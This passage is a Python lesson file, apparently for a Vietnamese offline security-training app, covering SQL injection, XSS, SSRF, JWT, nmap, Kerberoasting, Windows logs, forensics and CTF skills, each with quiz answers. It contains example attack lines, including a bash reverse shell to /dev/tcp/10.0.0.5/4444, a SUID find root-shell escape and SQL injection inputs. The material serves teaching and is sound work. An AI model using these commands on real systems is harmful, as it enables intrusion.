"""Kho bài học offline: đọc một đoạn kiến thức ngắn rồi gõ đáp án.

Mỗi bài: (topic, title, body, [câu hỏi]).
Mỗi câu hỏi: (q, [các cách viết đáp án được chấp nhận], explain).
Đáp án đầu tiên phải xuất hiện nguyên văn trong body (validate_lessons.py kiểm tra),
để người dùng luôn tìm được đáp án bằng cách đọc kỹ bài, như một bài lab.
Code trong body đặt giữa hai dấu `, app hiển thị bằng font monospace.
"""

LESSONS = [
    # ---------------- WEB ----------------
    ("web", "SQL injection: khi dữ liệu biến thành lệnh",
     "SQL injection xảy ra khi ứng dụng ghép thẳng dữ liệu người dùng vào câu truy vấn. Ví dụ trang sản phẩm chạy "
     "`SELECT name, price FROM products WHERE id = ` cộng với tham số id. Gửi `id=1 OR 1=1` thì điều kiện luôn đúng "
     "và trang trả về mọi dòng.\n\n"
     "Để đọc dữ liệu ở bảng khác, kẻ tấn công dùng toán tử UNION: nó nối kết quả của hai câu SELECT, với điều kiện "
     "hai câu có cùng số cột. Vì vậy bước đầu thường là dò số cột bằng `ORDER BY 1`, `ORDER BY 2`… cho tới khi trang báo lỗi.\n\n"
     "Cách phòng đúng là prepared statement (truy vấn tham số hoá): câu lệnh gửi tới cơ sở dữ liệu trước, dữ liệu gửi sau, "
     "nên dữ liệu không bao giờ được hiểu là lệnh. Lọc ký tự đặc biệt hay escape thủ công dễ sót và không thay được cách này.",
     [("Toán tử SQL nào nối kết quả của hai câu SELECT?", ["UNION"],
       "UNION gộp kết quả hai SELECT có cùng số cột, nên kẻ tấn công dò số cột trước rồi mới dùng UNION SELECT để kéo dữ liệu bảng khác."),
      ("Cách phòng SQL injection đúng gốc là dùng gì?", ["prepared statement", "prepared statements", "tham số hoá",
                                                       "truy vấn tham số hoá", "parameterized query", "parameterized"],
       "Prepared statement tách câu lệnh khỏi dữ liệu ngay từ giao thức, nên dù dữ liệu chứa dấu nháy hay từ khoá SQL cũng chỉ là dữ liệu.")]),

    ("web", "XSS: chạy JavaScript trên trình duyệt người khác",
     "Cross-site scripting (XSS) cho phép kẻ tấn công chèn JavaScript chạy trong trang của nạn nhân, với quyền của chính "
     "trang đó: đọc nội dung, gửi request thay người dùng, lấy token.\n\n"
     "Có ba dạng chính. Reflected XSS: payload nằm trong request (thường là tham số URL) và được phản chiếu ngay vào phản hồi, "
     "nên nạn nhân phải bấm link độc. Stored XSS: payload được lưu trên server (bình luận, tên hiển thị) và chạy với mọi người "
     "mở trang. DOM-based XSS: lỗi nằm ở JavaScript phía client, ví dụ gán `location.hash` thẳng vào `innerHTML`.\n\n"
     "Phòng thủ chính là encode dữ liệu đúng ngữ cảnh khi xuất ra HTML. Cờ HttpOnly trên cookie khiến JavaScript không đọc "
     "được cookie phiên, giảm thiệt hại nhưng không chặn được XSS. Content-Security-Policy (CSP) giới hạn nguồn script được chạy, "
     "là lớp phòng thủ thứ hai.",
     [("Dạng XSS nào lưu payload trên server và chạy với mọi người mở trang?", ["Stored XSS", "stored"],
       "Stored XSS nguy hiểm nhất vì không cần dụ ai bấm link: ai mở trang có bình luận độc là dính."),
      ("Cờ nào trên cookie khiến JavaScript không đọc được cookie đó?", ["HttpOnly", "http only"],
       "HttpOnly chặn document.cookie đọc cookie phiên, nhưng script độc vẫn gửi request thay người dùng được, nên nó chỉ giảm thiệt hại.")]),

    ("web", "IDOR: đổi một con số, xem dữ liệu người khác",
     "IDOR (Insecure Direct Object Reference) là lỗi kiểm soát truy cập: server nhận một định danh do người dùng gửi lên rồi trả "
     "về đối tượng tương ứng mà không kiểm tra người đó có quyền hay không. Ví dụ `GET /api/invoices/1042` trả hoá đơn của bạn, "
     "đổi thành 1043 lại xem được hoá đơn người khác.\n\n"
     "Đổi sang UUID khó đoán chỉ làm khó việc dò, không sửa gốc lỗi, vì UUID vẫn có thể lộ qua log, link chia sẻ hay API khác. "
     "Cách sửa là kiểm tra quyền sở hữu ở phía server cho mọi request.\n\n"
     "Trong OWASP Top 10 bản 2021, nhóm Broken Access Control mang mã A01 và đứng đầu danh sách; IDOR là ví dụ điển hình của nhóm này.",
     [("Viết tắt của lỗi trả về đối tượng theo định danh mà không kiểm tra quyền?", ["IDOR"],
       "IDOR là Insecure Direct Object Reference. Thử đổi id trong URL hay body là bước kiểm thử cơ bản với mọi API."),
      ("Trong OWASP Top 10 2021, Broken Access Control mang mã nào?", ["A01", "A01:2021", "a1"],
       "Broken Access Control đứng đầu OWASP Top 10 2021, vượt cả injection, vì xuất hiện ở rất nhiều ứng dụng được kiểm thử.")]),

    ("web", "SSRF: bắt server gửi request hộ",
     "SSRF (Server-Side Request Forgery) xảy ra khi ứng dụng tải một URL do người dùng cung cấp, ví dụ tính năng xem trước link "
     "hay nhập ảnh từ URL. Kẻ tấn công đổi URL để server gửi request tới nơi bên ngoài không với tới được: dịch vụ nội bộ, cổng "
     "quản trị, hoặc dịch vụ metadata của cloud.\n\n"
     "Trên AWS, dịch vụ metadata nằm ở địa chỉ `169.254.169.254`. Với IMDSv1, chỉ một request GET là đọc được thông tin, kể cả "
     "credential tạm của IAM role gắn với máy. IMDSv2 bắt buộc lấy token bằng một request PUT trước, nên lỗ SSRF chỉ gửi được "
     "GET khó khai thác hơn nhiều.\n\n"
     "Phòng thủ: chỉ cho phép danh sách đích đã duyệt, phân giải DNS rồi kiểm tra IP đích (tránh DNS rebinding), chặn dải IP "
     "nội bộ và bật IMDSv2.",
     [("Địa chỉ IP của dịch vụ metadata trên AWS là gì?", ["169.254.169.254"],
       "169.254.169.254 là địa chỉ link-local, chỉ gọi được từ chính máy ảo, nên SSRF là cách điển hình để với tới nó."),
      ("IMDSv2 bắt lấy token bằng phương thức HTTP nào?", ["PUT"],
       "Yêu cầu PUT kèm header riêng khiến phần lớn lỗ SSRF (vốn chỉ gửi được GET) không lấy được token.")]),

    ("web", "JWT: token ai cũng đọc được",
     "JSON Web Token (JWT) gồm ba phần ngăn bởi dấu chấm: header, payload và chữ ký, mỗi phần mã hoá Base64URL. Payload chỉ được "
     "encode chứ không được mã hoá, nên ai cầm token cũng đọc được nội dung: đừng nhét bí mật vào đó.\n\n"
     "Header có trường `alg` cho biết thuật toán ký. Lỗi kinh điển là server tin vào alg do client gửi. Đặt alg thành none và bỏ "
     "chữ ký, thư viện cấu hình sai sẽ chấp nhận token giả. Biến thể khác: đổi RS256 sang HS256 rồi dùng khoá công khai của server "
     "làm khoá HMAC.\n\n"
     "Server phải cố định thuật toán được phép, kiểm tra chữ ký, hạn dùng (`exp`) và người nhận (`aud`) trước khi tin bất cứ thứ gì "
     "trong payload.",
     [("JWT gồm mấy phần ngăn bởi dấu chấm?", ["ba", "3"],
       "Header, payload và chữ ký. Dán token vào jwt.io hay giải Base64URL từng phần là đọc được header và payload."),
      ("Giá trị alg nào khiến server cấu hình sai bỏ qua kiểm tra chữ ký?", ["none"],
       "alg none nghĩa là không ký. Thư viện an toàn phải từ chối nó trừ khi lập trình viên cho phép rõ ràng.")]),

    # ---------------- NETWORK ----------------
    ("network", "Bắt tay TCP và cách nmap quét cổng",
     "Một kết nối TCP bắt đầu bằng bắt tay ba bước: client gửi SYN, server trả SYN-ACK, client gửi ACK. Nếu cổng đóng, server trả "
     "gói có cờ RST.\n\n"
     "Nmap dựa vào đó để quét. Khi chạy với quyền root, kiểu quét mặc định là SYN scan (`-sS`): gửi SYN, thấy SYN-ACK thì đánh dấu "
     "cổng mở rồi gửi RST cắt ngang, không hoàn tất bắt tay, nên còn gọi là half-open scan. Không có quyền root, nmap dùng connect "
     "scan (`-sT`), gọi hàm connect() của hệ điều hành và hoàn tất cả ba bước.\n\n"
     "Nếu thử nhiều lần mà không nhận được gì, nmap đánh dấu cổng là filtered: thường có firewall đã lặng lẽ bỏ gói.",
     [("Server gửi gói có cờ TCP nào khi cổng đóng?", ["RST", "reset"],
       "RST báo \"không có ai nghe ở cổng này\". Không nhận được gì cả mới là dấu hiệu bị firewall lọc."),
      ("Tuỳ chọn nmap nào chạy SYN scan?", ["-sS"],
       "-sS gửi SYN rồi cắt bằng RST, nhanh và ít để lại log ứng dụng hơn connect scan -sT.")]),

    ("network", "DNS: bản ghi, cổng 53 và zone transfer",
     "DNS phân giải tên miền thành địa chỉ IP. Mỗi loại bản ghi có một việc: A trỏ tới IPv4, AAAA trỏ tới IPv6, CNAME là bí danh "
     "trỏ sang tên khác, MX chỉ máy chủ nhận thư, TXT chứa văn bản tuỳ ý, thường dùng cho SPF, DKIM hay xác minh tên miền.\n\n"
     "Truy vấn thông thường đi qua UDP cổng 53. Khi phản hồi quá lớn, hoặc khi chuyển cả vùng giữa các máy chủ (zone transfer, "
     "loại truy vấn AXFR), DNS dùng TCP cũng ở cổng 53. Máy chủ cấu hình sai cho phép AXFR với bất kỳ ai sẽ để lộ toàn bộ tên "
     "máy con trong vùng, món quà cho bước trinh sát: `dig axfr @ns1.example.com example.com`.\n\n"
     "Kẻ tấn công còn dùng DNS tunneling: nhét dữ liệu vào tên miền con dài, trông ngẫu nhiên, để lén chuyển dữ liệu ra ngoài qua "
     "đường DNS vốn ít bị chặn.",
     [("Loại bản ghi DNS nào chỉ máy chủ nhận thư của tên miền?", ["MX"],
       "MX (Mail Exchanger) cho biết thư gửi tới tên miền đi về máy chủ nào, kèm độ ưu tiên."),
      ("Loại truy vấn dùng để chuyển toàn bộ vùng DNS là gì?", ["AXFR"],
       "AXFR là full zone transfer. Chỉ nên cho phép giữa máy chủ chính và máy chủ phụ của chính bạn.")]),

    ("network", "ARP spoofing: đứng giữa mạng LAN",
     "Trong mạng LAN, muốn gửi gói tới một IP thì máy cần biết địa chỉ MAC tương ứng. Giao thức ARP lo việc này: máy hỏi "
     "\"ai giữ 192.168.1.1?\" và chủ của IP đó trả lời bằng MAC của mình. Câu trả lời được lưu vào ARP cache.\n\n"
     "ARP không có xác thực. Kẻ tấn công gửi các gói ARP reply giả, tuyên bố MAC của mình ứng với IP của gateway. Nạn nhân cập nhật "
     "cache và gửi mọi gói ra Internet qua máy kẻ tấn công: một cuộc man-in-the-middle. Kỹ thuật này gọi là ARP spoofing hay ARP "
     "poisoning.\n\n"
     "Trên switch doanh nghiệp, tính năng Dynamic ARP Inspection (DAI) đối chiếu gói ARP với bảng DHCP snooping và bỏ các gói không khớp.",
     [("ARP ánh xạ địa chỉ IP sang loại địa chỉ nào?", ["MAC", "mac address", "địa chỉ mac"],
       "ARP nối tầng 3 (IP) với tầng 2 (MAC). Vì không có xác thực nên ai trong LAN cũng trả lời giả được."),
      ("Tính năng switch nào chặn gói ARP giả dựa trên bảng DHCP snooping?", ["Dynamic ARP Inspection", "DAI"],
       "DAI chỉ tin cặp IP và MAC mà DHCP snooping đã ghi nhận, nên gói ARP giả mạo gateway bị loại.")]),

    ("network", "Số cổng cần thuộc lòng",
     "Thuộc số cổng giúp đọc kết quả quét nhanh hơn nhiều: 21 FTP, 22 SSH, 23 Telnet, 25 SMTP, 53 DNS, 80 HTTP, 110 POP3, "
     "143 IMAP, 443 HTTPS, 445 SMB, 3306 MySQL, 3389 RDP, 5432 PostgreSQL, 6379 Redis; 8080 thường là HTTP phụ hoặc proxy.\n\n"
     "Vài cổng đáng chú ý khi pentest: 445 (SMB) từng là đường lây của WannaCry qua lỗ hổng EternalBlue; 3389 (RDP) mở ra Internet "
     "là mục tiêu dò mật khẩu hàng đầu; 6379 (Redis) cấu hình cũ không có mật khẩu và có thể bị lợi dụng để ghi file.\n\n"
     "Số cổng chỉ là quy ước, dịch vụ chạy ở cổng nào cũng được. Dùng `nmap -sV` để nhận diện dịch vụ thật.",
     [("Cổng mặc định của RDP là bao nhiêu?", ["3389"],
       "3389 là Remote Desktop. RDP lộ ra Internet là một trong những đường vào phổ biến nhất của ransomware."),
      ("Lỗ hổng SMB mà WannaCry dùng để lây lan tên là gì?", ["EternalBlue", "eternal blue"],
       "EternalBlue (MS17-010) khai thác SMBv1 qua cổng 445, giúp WannaCry tự lây từ máy này sang máy khác năm 2017.")]),

    # ---------------- PENTEST ----------------
    ("pentest", "Reverse shell và bind shell",
     "Khi khai thác được lỗi thực thi lệnh, pentester muốn một shell tương tác. Có hai kiểu. Bind shell: máy nạn nhân mở một cổng "
     "và chờ kẻ tấn công kết nối vào. Reverse shell: máy nạn nhân chủ động kết nối ngược ra máy kẻ tấn công.\n\n"
     "Reverse shell phổ biến hơn vì firewall thường chặn kết nối đi vào nhưng thả lỏng kết nối đi ra. Bên tấn công mở cổng lắng "
     "nghe, ví dụ `nc -lvnp 4444`, rồi cho máy nạn nhân chạy `bash -i >& /dev/tcp/10.0.0.5/4444 0>&1`.\n\n"
     "Shell từ netcat rất thô: không có tab, bấm Ctrl+C là giết luôn shell. Mẹo quen thuộc là nâng cấp bằng module pty của Python: "
     "`python3 -c 'import pty; pty.spawn(\"/bin/bash\")'` để có TTY.",
     [("Kiểu shell nào để máy nạn nhân chủ động kết nối ra ngoài?", ["reverse shell", "reverse"],
       "Reverse shell đi theo chiều ra, chiều mà firewall thường cho qua, nên hay thành công hơn bind shell."),
      ("Module Python nào dùng để sinh TTY khi nâng cấp shell?", ["pty"],
       "pty.spawn tạo pseudo-terminal, giúp chạy được su, sudo, trình soạn thảo trong shell vừa chiếm được.")]),

    ("pentest", "Leo thang đặc quyền qua SUID",
     "Leo thang đặc quyền trên Linux thường bắt đầu bằng việc tìm file có bit SUID. Khi một file thực thi có SUID và thuộc root, "
     "ai chạy nó cũng chạy với quyền root. Lệnh tìm quen thuộc: `find / -perm -4000 -type f 2>/dev/null`.\n\n"
     "Chương trình như passwd cần SUID là bình thường. Nguy hiểm là khi công cụ có thể mở shell hay ghi file lại mang SUID, ví dụ "
     "find, vim, python. Trang GTFOBins tổng hợp cách lạm dụng từng binary như vậy. Chẳng hạn find có SUID thì "
     "`find . -exec /bin/sh -p \\; -quit` cho shell root.\n\n"
     "Một hướng khác là `sudo -l`: liệt kê các lệnh người dùng hiện tại được chạy bằng sudo, đôi khi không cần mật khẩu.",
     [("Trang nào tổng hợp cách lạm dụng binary Linux để leo thang đặc quyền?", ["GTFOBins", "gtfo bins"],
       "GTFOBins liệt kê theo từng binary: có SUID, có sudo, hay có capability thì khai thác thế nào."),
      ("Giá trị -perm dùng với find để tìm file SUID là gì?", ["-4000"],
       "4000 là bit SUID trong dạng bát phân; dấu trừ nghĩa là \"có ít nhất bit này\".")]),

    ("pentest", "Kerberoasting trong Active Directory",
     "Trong Active Directory, tài khoản dịch vụ được gắn SPN (Service Principal Name). Bất kỳ người dùng miền nào cũng xin được vé "
     "dịch vụ (TGS) cho một SPN, và một phần của vé đó được mã hoá bằng khoá dẫn xuất từ mật khẩu của tài khoản dịch vụ.\n\n"
     "Kerberoasting lợi dụng điều này: chỉ cần một tài khoản miền bình thường, kẻ tấn công xin vé cho các SPN, mang về và bẻ mật "
     "khẩu offline bằng hashcat (mode 13100 cho vé mã hoá RC4). Không có lần đăng nhập sai nào nên rất khó phát hiện qua log.\n\n"
     "Phòng thủ: đặt mật khẩu dài, ngẫu nhiên cho tài khoản dịch vụ (hoặc dùng gMSA để hệ thống tự xoay mật khẩu), tắt RC4, và theo "
     "dõi sự kiện 4769 (xin vé dịch vụ) có mã hoá yếu.",
     [("Tài khoản dịch vụ được gắn định danh gì để người dùng xin vé?", ["SPN", "service principal name"],
       "SPN gắn dịch vụ với tài khoản chạy nó. Tài khoản người dùng có SPN là mục tiêu Kerberoasting."),
      ("Mã sự kiện Windows ghi lại việc xin vé dịch vụ Kerberos là gì?", ["4769"],
       "4769 ghi lại yêu cầu vé dịch vụ. Hàng loạt 4769 với mã hoá RC4 từ một tài khoản là dấu hiệu Kerberoasting.")]),

    # ---------------- SOC ----------------
    ("soc", "Mã sự kiện Windows mà SOC phải thuộc",
     "Nhật ký Security của Windows là nguồn quan trọng bậc nhất của SOC. Vài mã cần thuộc: 4624 là đăng nhập thành công, 4625 là "
     "đăng nhập thất bại, 4688 là tạo tiến trình mới, 4720 là tạo tài khoản, 1102 là nhật ký Security bị xoá.\n\n"
     "Trong 4624, trường Logon Type cho biết cách đăng nhập: 2 là ngồi tại máy, 3 là qua mạng (ví dụ truy cập share), 10 là Remote "
     "Desktop. Một loạt 4625 dày đặc từ một IP rồi kết thúc bằng 4624 là dấu hiệu brute force thành công.\n\n"
     "Sự kiện 1102 đáng báo động: kẻ tấn công xoá nhật ký để xoá dấu vết, và chính hành động xoá lại để lại sự kiện này.",
     [("Mã sự kiện của đăng nhập thất bại là gì?", ["4625"],
       "4625 kèm mã lỗi cho biết sai mật khẩu hay tài khoản không tồn tại, hữu ích khi phân biệt dò tên người dùng và dò mật khẩu."),
      ("Logon Type nào tương ứng với Remote Desktop?", ["10", "mười"],
       "Logon Type 10 (RemoteInteractive) là RDP. Đăng nhập RDP lúc 3 giờ sáng từ IP lạ đáng được xem ngay.")]),

    ("soc", "Đọc header email lừa đảo: SPF, DKIM, DMARC",
     "Khi phân tích email lừa đảo, hãy đọc header thay vì tin tên hiển thị. Có ba cơ chế xác thực tên miền gửi. SPF liệt kê máy chủ "
     "được phép gửi thư cho tên miền (bản ghi TXT trong DNS). DKIM gắn chữ ký số vào thư, khoá công khai nằm trong DNS. DMARC kiểm "
     "tra tên miền ở trường From mà người đọc thấy có khớp (alignment) với tên miền đã qua SPF hoặc DKIM không, và quy định xử lý khi "
     "trượt: none, quarantine hoặc reject.\n\n"
     "Kết quả kiểm tra nằm trong header Authentication-Results. Xem thêm Return-Path và Reply-To: kẻ lừa đảo hay để Reply-To trỏ về "
     "hộp thư khác để nhận thư trả lời.\n\n"
     "Tên miền đặt DMARC `p=none` chỉ theo dõi, không chặn thư giả nào.",
     [("Cơ chế nào gắn chữ ký số vào thư?", ["DKIM"],
       "DKIM ký các header và nội dung chính; thư bị sửa trên đường đi hoặc giả mạo sẽ không khớp chữ ký."),
      ("Header nào chứa kết quả kiểm tra SPF, DKIM và DMARC?", ["Authentication-Results"],
       "Authentication-Results do máy chủ nhận ghi, nên tin được hơn các header mà người gửi tự đặt.")]),

    ("soc", "MITRE ATT&CK và luật Sigma",
     "MITRE ATT&CK là bộ tri thức về hành vi kẻ tấn công, chia theo tactic (mục tiêu, như Initial Access, Persistence, Exfiltration) "
     "và technique (cách làm). Mỗi technique có mã dạng T1xxx, ví dụ T1059 là Command and Scripting Interpreter, T1566 là Phishing. "
     "SOC dùng các mã này để gắn nhãn cảnh báo và đo độ phủ phát hiện.\n\n"
     "Sigma là định dạng YAML để viết luật phát hiện một lần rồi chuyển sang truy vấn của nhiều SIEM khác nhau như Splunk, Elastic, "
     "Microsoft Sentinel. Sigma với log giống như YARA với file và Snort với lưu lượng mạng.\n\n"
     "Một luật tốt ghi rõ nguồn log, điều kiện, mức độ, và các trường hợp dương tính giả đã biết.",
     [("Mã ATT&CK của kỹ thuật Phishing là gì?", ["T1566"],
       "T1566 thuộc tactic Initial Access, có các kỹ thuật con như file đính kèm độc và link độc."),
      ("Luật Sigma được viết bằng định dạng nào?", ["YAML"],
       "YAML dễ đọc và dễ chuyển đổi; công cụ như sigma-cli dịch luật sang SPL, KQL hay truy vấn Elastic.")]),

    ("soc", "Sysmon và cây tiến trình",
     "Sysmon là công cụ miễn phí của Sysinternals, ghi chi tiết hoạt động trên Windows vào nhật ký riêng. Sự kiện 1 của Sysmon là "
     "tạo tiến trình, kèm dòng lệnh đầy đủ, hash và tiến trình cha; sự kiện 3 là kết nối mạng; 11 là tạo file; 22 là truy vấn DNS.\n\n"
     "Quan hệ cha con của tiến trình là manh mối mạnh: Word (winword.exe) sinh ra powershell.exe gần như chắc chắn là macro độc. "
     "Dòng lệnh PowerShell có tham số `-enc` kèm chuỗi Base64 dài là lệnh bị che giấu, cần giải mã để xem.\n\n"
     "Khi phân loại cảnh báo, ghi rõ kết luận: true positive (tấn công thật), false positive (cảnh báo nhầm, cần chỉnh luật) hay "
     "benign true positive (đúng hành vi nhưng hợp lệ, như admin chạy công cụ quét).",
     [("Tiến trình Office nào sinh ra powershell.exe là dấu hiệu macro độc kinh điển?", ["winword.exe", "winword", "word"],
       "Ứng dụng văn phòng không có lý do gì để chạy PowerShell; chuỗi winword.exe → powershell.exe là cảnh báo đỏ."),
      ("Tham số PowerShell nào hay đi kèm lệnh bị che bằng Base64?", ["-enc", "-EncodedCommand"],
       "-enc là viết tắt của -EncodedCommand, nhận lệnh dạng Base64 UTF-16LE; giải mã ra là thấy lệnh thật.")]),

    # ---------------- DFIR ----------------
    ("dfir", "Thu bằng chứng theo thứ tự dễ mất",
     "Khi ứng cứu sự cố, bằng chứng phải thu theo thứ tự dễ mất (order of volatility), được mô tả trong RFC 3227: thanh ghi và cache "
     "CPU, rồi bộ nhớ RAM (bảng định tuyến, ARP cache, tiến trình, kết nối mạng), rồi file tạm, ổ đĩa, log ở máy khác, và cuối cùng "
     "là bản sao lưu.\n\n"
     "Vì vậy đừng vội tắt máy: tắt nguồn là mất sạch RAM, nơi có thể chứa mã độc chỉ chạy trong bộ nhớ, khoá giải mã hay phiên đăng "
     "nhập. WinPmem hay LiME dùng để dump RAM; Volatility dùng để phân tích bản dump.\n\n"
     "Mỗi bằng chứng cần được băm (SHA-256) ngay khi thu, và ghi chuỗi lưu giữ (chain of custody): ai thu, lúc nào, cất ở đâu, ai "
     "đã chạm vào.",
     [("RFC nào mô tả thứ tự thu thập bằng chứng?", ["3227", "RFC 3227"],
       "RFC 3227 (2002) là hướng dẫn kinh điển về thu thập và lưu giữ bằng chứng số."),
      ("Framework nào dùng để phân tích bản dump RAM?", ["Volatility"],
       "Volatility có plugin liệt kê tiến trình, kết nối mạng, DLL, và tìm mã được tiêm vào bộ nhớ.")]),

    ("dfir", "Persistence trên Windows: tìm chỗ mã độc tự chạy",
     "Sau khi vào được máy, kẻ tấn công muốn tồn tại qua lần khởi động lại (persistence). Các vị trí kinh điển cần kiểm tra: khoá "
     "registry `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run` và bản HKLM tương ứng, thư mục Startup, scheduled task, "
     "service mới tạo và WMI event subscription.\n\n"
     "Tạo scheduled task sinh sự kiện 4698 trong nhật ký Security; cài service mới sinh sự kiện 7045 trong nhật ký System.\n\n"
     "Công cụ Autoruns của Sysinternals liệt kê gần như mọi điểm tự chạy trên máy và cho ẩn các mục đã được Microsoft ký, giúp lọc ra "
     "thứ lạ rất nhanh.",
     [("Mã sự kiện khi một service mới được cài là gì?", ["7045"],
       "7045 nằm trong nhật ký System. Service tên ngẫu nhiên trỏ tới file trong thư mục Temp là dấu hiệu quen thuộc của công cụ tấn công."),
      ("Công cụ Sysinternals nào liệt kê các điểm tự chạy?", ["Autoruns"],
       "Autoruns gom Run key, service, task, driver, WMI… vào một chỗ và kiểm tra chữ ký số của từng mục.")]),

    ("dfir", "Dòng thời gian: Prefetch, MFT và timestomping",
     "Trên Windows, Prefetch giúp trả lời câu hỏi \"chương trình này đã từng chạy chưa, lúc nào?\". Mỗi file .pf trong "
     "`C:\\Windows\\Prefetch` ghi tên chương trình, số lần chạy và tối đa 8 thời điểm chạy gần nhất (Windows 8 trở lên).\n\n"
     "Trên NTFS, mọi file có một bản ghi trong Master File Table ($MFT), lưu các mốc thời gian MACB: Modified, Accessed, Changed và "
     "Born. Kẻ tấn công hay sửa mốc thời gian (timestomping), nhưng thường chỉ sửa được bộ $STANDARD_INFORMATION; bộ $FILE_NAME khó "
     "sửa hơn, nên so hai bộ là cách phát hiện quen thuộc.\n\n"
     "Ghép các nguồn thành một dòng thời gian chung (super timeline) bằng plaso, tức log2timeline, là bước cốt lõi của điều tra.",
     [("Kỹ thuật sửa mốc thời gian của file gọi là gì?", ["timestomping", "timestomp"],
       "Timestomping làm file độc trông như có từ lâu. So $STANDARD_INFORMATION với $FILE_NAME thường lộ ra sự chênh lệch."),
      ("Prefetch trên Windows 8 trở lên lưu tối đa bao nhiêu thời điểm chạy gần nhất?", ["8", "tám"],
       "Tám mốc thời gian chạy gần nhất cộng số lần chạy, đủ để dựng lại thời điểm công cụ tấn công được dùng.")]),

    # ---------------- CTF ----------------
    ("ctf", "Nhận mặt encoding: Base64, hex, Base32",
     "Trong CTF, nhận ra kiểu encoding là nửa trận. Base64 dùng 64 ký tự A–Z, a–z, 0–9, + và /, độ dài là bội số của 4 và hay kết "
     "thúc bằng dấu = để đệm. Hex chỉ có 0–9 và a–f, mỗi byte là 2 ký tự. Base32 chỉ có chữ in hoa và số từ 2 tới 7, thường đệm bằng "
     "nhiều dấu =.\n\n"
     "Encoding không phải mã hoá: không có khoá, ai cũng giải được. Chuỗi `ZmxhZ3s=` giải Base64 ra `flag{`, mẹo nhận nhanh flag bị "
     "encode.\n\n"
     "CyberChef gom hàng trăm thao tác (From Base64, XOR, ROT13…) thành công thức kéo thả, và chức năng Magic tự đoán chuỗi encoding "
     "nhiều lớp.",
     [("Trong hex, mỗi byte được viết bằng mấy ký tự?", ["2", "hai"],
       "Một byte có 256 giá trị, cần hai chữ số hệ 16 (00 tới ff)."),
      ("Công cụ web nào gom hàng trăm thao tác encode, decode thành công thức kéo thả?", ["CyberChef", "cyber chef"],
       "CyberChef do GCHQ phát hành, chạy hoàn toàn trên trình duyệt, gần như bắt buộc phải có trong bộ đồ nghề CTF.")]),

    ("ctf", "Magic bytes: file nói thật",
     "Đuôi file có thể nói dối, nhưng vài byte đầu tiên (magic bytes, file signature) thì khó hơn. PNG bắt đầu bằng `89 50 4E 47`, "
     "JPEG bằng `FF D8 FF`, ZIP (cả docx, apk, jar) bằng `50 4B 03 04`, tức hai chữ PK, PDF bằng `%PDF`, file thực thi Windows bằng "
     "`MZ`.\n\n"
     "Lệnh `file` trên Linux đọc magic bytes để đoán loại file. Khi đề CTF cho một ảnh \"hỏng\", mở bằng hex editor: thường là header "
     "bị sửa, hoặc có file khác gắn sau đuôi ảnh.\n\n"
     "binwalk quét và tách các file bị nhúng, còn `strings` lọc nhanh chuỗi đọc được, đôi khi lộ luôn flag.",
     [("Hai ký tự ASCII ở đầu mọi file ZIP là gì?", ["PK"],
       "PK là chữ đầu tên Phil Katz, tác giả định dạng ZIP. File apk, docx, jar đều là ZIP nên cũng bắt đầu bằng PK."),
      ("Công cụ nào quét và tách file bị nhúng trong file khác?", ["binwalk"],
       "binwalk -e tự nhận và giải nén các khối nhúng như zip, gzip, hệ thống file trong firmware.")]),

    ("ctf", "Bẻ hash: wordlist, hashcat và salt",
     "Hàm băm biến dữ liệu bất kỳ thành chuỗi độ dài cố định và không đảo ngược được. Nhận dạng qua độ dài hex: MD5 dài 32 ký tự, "
     "SHA-1 dài 40, SHA-256 dài 64. Trong /etc/shadow, tiền tố cho biết thuật toán: `$1$` là MD5-crypt, `$6$` là SHA-512-crypt, "
     "`$y$` là yescrypt.\n\n"
     "\"Bẻ\" hash thực chất là đoán: băm từng mật khẩu ứng viên rồi so sánh. rockyou.txt (khoảng 14 triệu mật khẩu rò rỉ) là wordlist "
     "kinh điển. Hashcat chạy trên GPU và chọn thuật toán bằng tham số `-m`, ví dụ `-m 0` cho MD5.\n\n"
     "Salt là chuỗi ngẫu nhiên trộn vào trước khi băm, khiến hai người cùng mật khẩu vẫn có hash khác nhau và vô hiệu hoá bảng tra "
     "sẵn (rainbow table).",
     [("Hash SHA-1 dạng hex dài bao nhiêu ký tự?", ["40", "bốn mươi"],
       "SHA-1 cho 160 bit, tức 20 byte, viết hex thành 40 ký tự."),
      ("Chuỗi ngẫu nhiên trộn vào mật khẩu trước khi băm gọi là gì?", ["salt"],
       "Salt riêng cho từng người dùng buộc kẻ tấn công bẻ từng hash một, thay vì tra một lần cho cả database.")]),

    ("ctf", "OSINT: ảnh, web cũ và tên người dùng",
     "Ảnh chụp bằng điện thoại thường mang theo metadata EXIF: hãng và đời máy, thời điểm chụp, đôi khi cả toạ độ GPS. Trong bài "
     "OSINT, `exiftool anh.jpg` là lệnh đầu tiên nên chạy.\n\n"
     "Khi không có metadata, tìm ảnh ngược bằng Google Lens, Yandex hay Bing để xác định địa điểm. Wayback Machine của Internet Archive "
     "lưu bản chụp cũ của website, hữu ích khi trang đã bị sửa hay xoá.\n\n"
     "Với tên người dùng, công cụ Sherlock dò xem tên đó có tài khoản trên hàng trăm trang. Nhớ giới hạn đạo đức: OSINT trong CTF làm "
     "trên dữ liệu đề cho, không đào bới đời tư người thật.",
     [("Loại metadata nào trong ảnh có thể chứa toạ độ GPS?", ["EXIF"],
       "EXIF lưu thông số máy và có thể cả vị trí. Nhiều mạng xã hội xoá EXIF khi đăng, nhưng ảnh gửi dạng file thì không."),
      ("Dịch vụ nào của Internet Archive lưu bản chụp cũ của website?", ["Wayback Machine", "wayback"],
       "web.archive.org cho xem trang ở từng thời điểm, kể cả file robots.txt hay JavaScript cũ để lộ đường dẫn ẩn.")]),

    # ---------------- CRYPTO ----------------
    ("crypto", "Đối xứng, bất đối xứng và forward secrecy",
     "Mã hoá đối xứng dùng một khoá chung cho cả mã hoá và giải mã, ví dụ AES: nhanh, nhưng hai bên phải có chung khoá trước. Mã hoá "
     "bất đối xứng dùng cặp khoá: khoá công khai để mã hoá hoặc kiểm tra chữ ký, khoá bí mật để giải mã hoặc ký. RSA và mật mã đường "
     "cong elliptic thuộc nhóm này.\n\n"
     "TLS kết hợp cả hai: dùng trao đổi khoá Diffie-Hellman trên đường cong elliptic với khoá tạm (ECDHE) để hai bên thống nhất một khoá "
     "phiên, rồi mã hoá dữ liệu bằng thuật toán đối xứng như AES-GCM hay ChaCha20-Poly1305.\n\n"
     "Vì khoá phiên được tạo mới mỗi lần, lộ khoá bí mật của server sau này cũng không giải mã được các phiên đã ghi lại: tính chất "
     "này gọi là forward secrecy.",
     [("Tên kiểu trao đổi khoá Diffie-Hellman trên đường cong elliptic với khoá tạm dùng trong TLS?", ["ECDHE"],
